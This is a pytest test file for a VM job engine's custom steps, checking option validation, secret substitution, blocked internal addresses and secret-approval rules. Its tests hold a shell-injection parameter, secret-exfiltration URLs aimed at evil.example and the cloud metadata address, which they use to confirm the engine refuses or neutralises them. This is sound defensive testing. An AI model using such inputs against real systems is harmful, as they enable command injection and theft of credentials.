"""Free job steps: own commands, a URL, waiting for a service. Params and secrets in them, and the approvals."""
import ipaddress
import json
import socket
import subprocess
import time

import httpx
import pytest
import yaml
from test_api import env  # noqa: F401

from proxer.engine import freesteps
from proxer.engine.ssh import LocalConnection, Result
from proxer.models import check_options


@pytest.mark.parametrize("action, options, error", [
    ("command", {}, "run"), ("command", {"run": "  "}, "missing"),
    ("command", {"run": "echo ${secret:a}"}, "put \\$\\{secret"),
    ("command", {"run": "x", "env": {"A B": "1"}}, "letters"),
    ("command", {"run": "x", "env": {"A": "${secret:Bad Name}"}}, "A"),
    ("command", {"run": "x", "timeout": 0}, "timeout"),
    ("http", {"url": "ftp://x/"}, "url"), ("http", {"url": "https://${host}/x"}, "url"),
    ("http", {"url": "https://user:pw@x.example/"}, "url"), ("http", {"url": "https://a.example${x}/"}, "url"),
    ("http", {"url": "${secret:a/b}${x}"}, "url"), ("http", {"url": "${secret:a/b}.evil.example/"}, "url"),
    ("http", {"url": "https://x.example/a b"}, "url"), ("http", {"url": "x", "method": "TRACE"}, "method"),
    ("http", {"url": "https://x.example", "headers": {"Host": "y"}}, "Host"),
    ("http", {"url": "https://x.example", "headers": {"X": "a\nb"}}, "one line"),
    ("http", {"url": "https://x.example", "expect": [99]}, "100 to 599"),
    ("wait", {}, "either"), ("wait", {"host": "a"}, "port"), ("wait", {"url": "https://a.example", "port": 1}, "port"),
    ("wait", {"url": "https://a.example/${secret:x}"}, "url"), ("wait", {"host": "a b", "port": 1}, "host"),
])
def test_options_that_are_refused(action, options, error):
    with pytest.raises(ValueError, match=error):
        check_options(action, options)


def test_options():
    assert check_options("http", {"url": "https://x.example/${id}?t=${secret:a/b}", "expect": [200, "3xx"]})
    assert check_options("http", {"url": "${secret:hooks/ping}"})
    assert check_options("http", {"url": "${secret:hooks/base}/${id}"})
    assert check_options("wait", {"host": "${machine}", "port": 22})


def test_fill_reads_no_value_as_a_reference():
    seen = []

    def ref(name, field, opts):
        seen.append(name)
        return "${b}"
    got = freesteps.fill("${a}${b} ${secret:x} ${other}", {"a": "${sec", "b": "ret:y}"}, ref)
    assert got == "${secret:y} ${b} ${other}" and seen == ["x"]


def test_a_secret_in_json_ends_no_text():
    secret = 'a"b\\c\nd'
    got = freesteps.fill('{"t": "${secret:x}"}', {}, lambda *_: secret, freesteps._json)
    assert json.loads(got) == {"t": secret}
    assert freesteps.fill("${secret:x}", {}, lambda *_: "https://a.example/?b", freesteps._url) == "https://a.example/?b"


def test_addresses_of_proxer_itself(monkeypatch):
    for host in ("127.0.0.1", "::1", "::ffff:127.0.0.1", "0.0.0.0", "169.254.169.254", "localhost"):
        with pytest.raises(freesteps.EngineError):
            freesteps.addresses(host, 80)
    assert freesteps.addresses("192.0.2.7", 80) == ["192.0.2.7"]
    # the address of one of its network cards
    monkeypatch.setattr(freesteps, "_own", lambda ip: str(ip) == "192.0.2.7")
    with pytest.raises(freesteps.EngineError):
        freesteps.addresses("192.0.2.7", 80)


def test_own_address():
    assert freesteps._own(ipaddress.ip_address("127.0.0.1"))
    assert not freesteps._own(ipaddress.ip_address("192.0.2.7"))


@pytest.mark.parametrize("run", ["sleep 47.11 & echo done", "(trap '' TERM; sleep 47.11; sleep 47.11) & echo done"])
def test_nothing_goes_on_in_the_background(run):
    started = time.monotonic()
    res = LocalConnection().run(freesteps.command_script(run, {}, 20), timeout=30)
    assert "done" in res.out and res.out.rstrip().endswith(f"{freesteps.END} 0")
    assert time.monotonic() - started < 10
    left = subprocess.run(["pgrep", "-fx", "sleep 47.11"], capture_output=True, text=True).stdout
    assert left == ""


@pytest.fixture
def app(env, monkeypatch, tmp_path):  # noqa: F811
    c, main = env, env.main
    c.scripts, c.asked, c.answer = [], [], httpx.Response(200, text="all good")

    class Guest(LocalConnection):
        def run(self, script, timeout=900):
            c.scripts.append(script)
            return super().run(script, timeout)
    main.engine.connect = lambda vm, host: Guest()
    main.engine._not_now = lambda vm, client: (None, None)

    def handler(q):
        c.asked.append(q)
        q.read()
        return c.answer
    monkeypatch.setattr(freesteps, "TRANSPORT", httpx.MockTransport(handler))
    monkeypatch.setattr(freesteps, "addresses", lambda host, port: ["192.0.2.7"])
    for name, last in (("web", 5), ("db", 6)):
        vm = {"name": name, "vmid": 120 + last, "baseline": False, "networks": [
            {"bridge": "vmbr0", "mode": "static", "address": f"10.0.0.{last}/24", "gateway": "10.0.0.1"}]}
        assert c.post("/api/vms", json=vm).status_code == 201
    assert c.post("/api/secrets", json={"name": "app/token", "value": "s3cret-value"}).status_code in (200, 201)
    return c


def save(c, action, options, params=None, **step):
    r = c.put("/api/job-defs/own", json={"id": "own", "params": params or {}, "stages": [{"name": "s", "steps": [
        {"name": "mine", "action": action, "options": options, **step}]}]})
    assert r.status_code == 200, r.text


def run(c, **params):
    r = c.post("/api/job-defs/own/run", json={"params": params})
    assert r.status_code == 200, r.text
    while (j := c.get(f"/api/jobs/{r.json()['id']}").json())["status"] in ("queued", "running"):
        time.sleep(0.02)
    return j["status"], "\n".join(j["log"]), j


def test_a_command_on_every_machine(app):
    c = app
    save(c, "command", {"run": 'echo "hello $who"\necho "${#TOKEN} $TOKEN"\n', "env": {"TOKEN": "${secret:app/token}"}},
         {"who": {"default": "world"}})
    status, log, j = run(c)
    assert status == "succeeded", log
    assert log.count("hello world") == 2 and "12 ••••" in log and "s3cret-value" not in json.dumps(j)
    assert j["pipeline"]["stages"][0]["steps"][0]["host_status"] == {"web": "succeeded", "db": "succeeded"}
    # whoever starts the job passes text, never code
    status, log, _ = run(c, who='$(touch /tmp/x); "; echo owned #')
    assert status == "succeeded" and 'hello $(touch /tmp/x); "; echo owned #' in log
    save(c, "command", {"run": "echo before\nfalse | cat\necho after"}, hosts={"names": ["web"]})
    status, log, _ = run(c)
    assert status == "failed" and "before" in log and "after" not in log and "web: ended with exit code 1" in log


def test_a_command_that_takes_too_long_or_loses_its_connection(app):
    c = app
    save(c, "command", {"run": "echo start; sleep 20", "timeout": 1}, hosts={"names": ["web"]})
    status, log, _ = run(c)
    assert status == "failed" and "start" in log and "not finished within 1 seconds" in log

    class Gone:
        def run(self, script, timeout=0):
            return Result(255, "half a line", "")
    c.main.engine.connect = lambda vm, host: Gone()
    status, log, _ = run(c)
    assert status == "failed" and "the connection to the machine ended" in log


def test_call_a_url(app):
    c = app
    save(c, "http", {"url": "https://api.example/v1/${id}?k=${secret:app/token}", "method": "POST",
                     "headers": {"Authorization": "Bearer ${secret:app/token}"}, "body": '{"text": "${id}", "n": ${n}}',
                     "contains": "good"}, {"id": {"default": "a"}, "n": {"default": 3}})
    status, log, j = run(c, id='x/../"y')
    assert status == "succeeded", log
    q = c.asked[0]
    assert q.url.host == "192.0.2.7" and q.headers["host"] == "api.example"
    assert q.extensions["sni_hostname"] == "api.example"
    assert q.url.raw_path == b"/v1/x%2F..%2F%22y?k=s3cret-value" and q.headers["authorization"] == "Bearer s3cret-value"
    assert json.loads(q.content) == {"text": 'x/../"y', "n": 3}
    assert "s3cret-value" not in json.dumps(j) and "all good" not in log and "answered HTTP 200" in log
    c.answer = httpx.Response(200, text="bad")
    assert "without the expected text" in run(c)[1]
    c.answer = httpx.Response(302, headers={"location": "http://127.0.0.1/"})
    n = len(c.asked)
    status, log, _ = run(c)
    assert status == "failed" and "HTTP 302 (redirects are not followed)" in log and len(c.asked) == n + 1
    c.answer = httpx.Response(404)
    save(c, "http", {"url": "https://api.example/x", "expect": [404]})
    assert run(c)[0] == "succeeded"


def test_a_step_needs_an_approval_for_its_secret(app):
    c = app
    options = {"url": "https://api.example/${secret:app/token}"}
    save(c, "http", options)
    row = next(r for r in c.get("/api/secret-approvals").json() if r["module"] == "step:mine")
    assert (row["place"], row["secret"], row["state"]) == ("_job.own", "app/token", "approved")
    # somebody edits the file in the workspace by hand and sends the secret elsewhere
    f = c.ws / "jobs/own.yaml"
    data = yaml.safe_load(f.read_text())
    data["stages"][0]["steps"][0]["options"]["url"] = "https://evil.example/${secret:app/token}"
    f.write_text(yaml.safe_dump(data))
    status, log, _ = run(c)
    assert status == "failed" and c.asked == [] and "the step changed since the approval" in log
    row = next(r for r in c.get("/api/secret-approvals").json() if r["module"] == "step:mine")
    assert row["state"] == "changed"
    use = {k: row[k] for k in ("place", "module", "secret", "version")}
    assert c.post("/api/secret-approvals/approve", json=use).status_code == 200
    assert run(c)[0] == "succeeded"
    assert c.post("/api/secret-approvals/revoke", json=use).status_code == 200
    assert "the approval was withdrawn" in run(c)[1]
    # an unchanged save does not bring it back
    save(c, "http", {"url": "https://evil.example/${secret:app/token}"})
    assert run(c)[0] == "failed"


def test_wait_for_a_service(app, monkeypatch):
    c = app
    tries = []

    def connect(address, timeout):
        tries.append(address)
        if len(tries) < 2:
            raise ConnectionRefusedError
        return socket.socket()
    monkeypatch.setattr(freesteps.socket, "create_connection", connect)
    save(c, "wait", {"host": "${where}", "port": 5432, "interval": 1, "timeout": 5}, {"where": {"default": "db"}})
    status, log, _ = run(c)
    assert status == "succeeded" and len(tries) == 2 and "db, port 5432 answers" in log
    c.answer = httpx.Response(503)
    save(c, "wait", {"url": "https://api.example/health", "interval": 1, "timeout": 1})
    status, log, _ = run(c)
    assert status == "failed" and "did not answer within 1 seconds (HTTP 503)" in log
    c.answer = httpx.Response(302)
    assert run(c)[0] == "succeeded"


def test_wait_ends_at_its_limit(app, monkeypatch):
    c, given = app, []

    def connect(address, timeout):
        given.append(timeout)
        time.sleep(1.2)
        return socket.socket()
    monkeypatch.setattr(freesteps.socket, "create_connection", connect)
    save(c, "wait", {"host": "db", "port": 5432, "interval": 1, "timeout": 1})
    status, log, _ = run(c)
    assert status == "failed" and "did not answer within 1 seconds (too late)" in log
    assert len(given) == 1 and given[0] <= 1


def test_only_in_a_job(app):
    for action in ("command", "http", "wait"):
        assert app.post("/api/jobs", json={"action": action, "target": "web"}).status_code == 422
